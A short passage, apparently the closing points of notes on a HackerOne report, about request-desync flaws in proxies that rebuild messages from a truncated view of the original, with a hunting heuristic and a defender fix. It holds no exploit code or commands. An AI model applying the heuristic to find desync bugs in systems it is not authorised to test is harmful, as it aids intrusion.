proxy/gateway that rebuilds messages from a TRUNCATED view of the original (header-count caps, size caps, field filters) while forwarding the original framing is a desync candidate - hunt for silent truncation wherever two components hold different views of the same message; (6) defender fix shape: reject (not truncate) oversized header sets, and never rebuild outbound messages from a lossy view of the inbound one.

> Source: https://hackerone.com/reports/3564941
